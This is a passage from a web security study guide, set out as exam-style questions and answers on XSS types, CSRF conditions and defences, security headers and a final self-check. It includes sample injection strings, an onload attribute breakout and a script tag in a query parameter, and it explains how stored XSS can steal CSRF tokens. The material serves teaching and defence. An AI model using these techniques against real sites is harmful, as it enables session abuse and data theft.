**Answer:** (a) **DOM-based XSS** [WEB-6]. (b) The JS inserts the value into `<img src="…searchTerms=` + value + `">`; the first `"` closes the `src` attribute so `onload="alert()"` becomes a new attribute, which runs when the image loads. (c) The vulnerability is in **client-side code**: the browser builds the dangerous HTML itself, so server output encoding never sees or controls that step. The JS must be fixed to handle untrusted data safely. *(📎 "must be fixed in the client code" is my conclusion from the slide's definition.)*

**Q29 ✍️ (Three prevention methods).** List the three XSS prevention methods in the slides with one example each.
**Answer:** (1) **Encode output** — `<` → `&lt;` so tags show as text. (2) **Filter input** — e.g., accept URLs only if they start with http/https; require integers where numbers are expected; allow only expected characters. (3) **Appropriate response headers** — `Content-Type` and `X-Content-Type-Options` so browsers interpret responses as intended [WEB-7].

**Q30 🧩 (Which defence).** A page expects `?id=42` but an attacker sends `?id=<script>…</script>`. Which defence directly stops this and how?
**Answer:** **Filter input on arrival** — validate that the value contains an actual **integer**; anything else is rejected before use [WEB-7]. Encoding on output would be the second layer.

**Q31 🧩 (Headers).** An API returns plain text/JSON containing user-supplied content. A browser interprets one response as HTML and runs script in it. Which fix applies?
**Answer:** Use the **Content-Type** header correctly and add **X-Content-Type-Options** so the browser interprets responses that aren't meant to hold HTML/JS the way the server intends [WEB-7].

**Q32 🔘 (CSRF conditions).** An email-change request needs the user's **current password** in the body. Which CSRF condition is missing, and what's the result?
A) Relevant action  B) Cookie-based session  C) No unpredictable parameters  D) None; attack still works
**Answer: C.** The request contains a value the attacker can't know, so the **"no unpredictable request parameters"** condition fails and CSRF can't forge it [WEB-8]. (A CSRF token has the same effect.)

**Q33 🧩 (FAQ: how did it get the cookie?).** A student says: "The attacker's page can't read my Facebook cookie, so how did the CSRF attack change my email?" Answer them.
**Answer:** The exploit page **never needed** the cookie. When the victim opens it, their **browser** auto-submits the hidden form to FB, and the browser **automatically attaches the victim's cookie** to any request to FB. FB sees a valid session and changes the email. The attacker only *forces* the request; he never *reads* the cookie [WEB-13].

**Q34 🧩 (FAQ: why not in step 1?).** "The attacker already captured the change-email POST in step 1. Why not just replay it to change the victim's email?"
**Answer:** The captured request carries the **attacker's own session cookie**, so replaying it changes **the attacker's** email. Only the victim's browser holds the victim's cookie, which is why the attacker needs the exploit page to make the **victim's** browser send the request [WEB-13].

**Q35 🔘 (Defence matching).** "Determines whether one website's cookie is used on requests started by another website." Which defence?
A) CSRF tokens  B) SameSite cookies  C) Referer-based validation  D) Output encoding
**Answer: B** [WEB-14]. Tokens = secret value in requests; Referer validation = checking where the request came from; encoding is an XSS defence.

**Q36 🧩 (XSS vs CSRF capability).** An attacker wants to **read** the victim's private message list and send it to his server. Which attack could do this: XSS, CSRF, or both?
**Answer:** **XSS.** It is "two-way": injected script can issue requests, **read the responses, and exfiltrate** data [WEB-15]. CSRF is "one-way": the attacker can make the victim send a request but **cannot see the response**.

**Q37 ✍️ (Token vs reflected XSS).** How can a CSRF token help prevent reflected XSS, and what's a limit?
**Answer:** Reflected XSS needs a crafted URL the victim opens. If the site requires a valid, unpredictable `csrf-token` in that URL, the attacker can't build a working link for the victim [WEB-15]. The slide frames this for **reflected** XSS; it doesn't address stored XSS where the payload is already in the page *(📎 my note)*.

**Q38 🧩 (Combined scenario).** A social site (a) lets users post comments without checking content, and (b) changes email with a plain POST using only the session cookie and the new email. List every vulnerability, the attack for each, and the best fix. Then explain why fixing only (b) with a CSRF token might not be enough.
**Answer:**
- **(a) Stored XSS** — attacker posts script; all viewers run it. **Fix:** encode output, filter input, set correct headers [WEB-7].
- **(b) CSRF** — all three conditions hold: relevant action (change email), cookie-based session, no unpredictable parameter. Attacker builds a hidden auto-submit form page and lures victims via comment/message [WEB-8…12]. **Fix:** CSRF token (plus SameSite cookies / Referer validation) [WEB-14].
- **Why a token alone isn't enough** *(📎 beyond slides, from the "two-way" property in [WEB-15])*: because stored XSS can **read responses**, the injected script can fetch the page, read the CSRF token, and then forge a valid request. So the XSS hole must be fixed too.

---

## ✅ Final self-check (60 seconds)
- Can you define each of: asset, attack path, attack surface, threat, defect, vulnerability **with the castle story**?
- Can you state **C, I, A, NR** with technique + loss example + the 3 slide questions (interception, stolen key, detect-the-problem)?
- Can you separate **Reflected / Stored / DOM** by *where the payload is* and *where the bug is*?
- Can you recite the **3 CSRF conditions**, the **3 CSRF steps**, the **3 CSRF defences**, and answer the **3 FAQs**?
- Can you say **one-way vs two-way** and why XSS beats CSRF tokens?
- Can you run a CRC division and check a received frame?

*End of study guide.*
